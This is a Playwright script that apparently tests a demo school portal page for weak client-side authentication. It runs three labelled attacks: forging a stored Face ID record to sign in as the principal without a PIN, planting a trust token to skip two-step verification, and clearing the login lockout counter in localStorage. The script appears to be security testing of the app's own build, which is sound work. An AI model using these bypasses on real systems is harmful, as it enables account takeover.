const { chromium, devices } = require("playwright");
(async () => {
  const b = await chromium.launch(); const ctx = await b.newContext({ ...devices["iPhone 13"] }); const p = await ctx.newPage(); const W = (t = 400) => p.waitForTimeout(t);
  await p.goto("file://" + process.cwd() + "/../source/ScholarHelm-JA.html"); await W(800);
  // Attack 1: forge a remembered Face ID account for the principal, without knowing any PIN.
  await p.evaluate(() => localStorage.setItem("sc-bio-acct", JSON.stringify({ "admin:sf1": { key: "admin:sf1", role: "admin", name: "Mrs. Paulette Henry", sub: "Principal", restore: { admin: "sf1", staff: null }, cred: "demo", at: Date.now() } })));
  await p.reload(); await W(800);
  await p.click('.bio-welcome [data-bioa-signin]'); await W(2800);
  console.log("forged Face ID ->", await p.evaluate(() => document.querySelector("#nav-title").textContent), "|", await p.getAttribute("#role-btn", "aria-label"));
  await p.click("#role-btn"); await W(300); await p.click("#sign-out"); await W(400);
  // Attack 2: skip two-step verification by planting a trust token, then use the demo PIN.
  await p.evaluate(() => localStorage.setItem("sc-trust", JSON.stringify({ "teacher:guide": Date.now() + 9e9 })));
  await p.click('[data-role="teacher"]'); await p.fill("[name=sid]", "DHS-GUIDE"); await p.fill("[name=pin]", "2468"); await p.click("#auth-form button[type=submit]"); await W(700);
  console.log("2-step skipped ->", await p.getAttribute("#role-btn", "aria-label"), "| tfa form shown:", await p.locator("#tfa-form").count());
  // Attack 3: clear the lockout counter.
  await p.evaluate(() => localStorage.removeItem("sc-fails")); console.log("lockout record cleared: yes (any user can do this)");
  await b.close();
})();
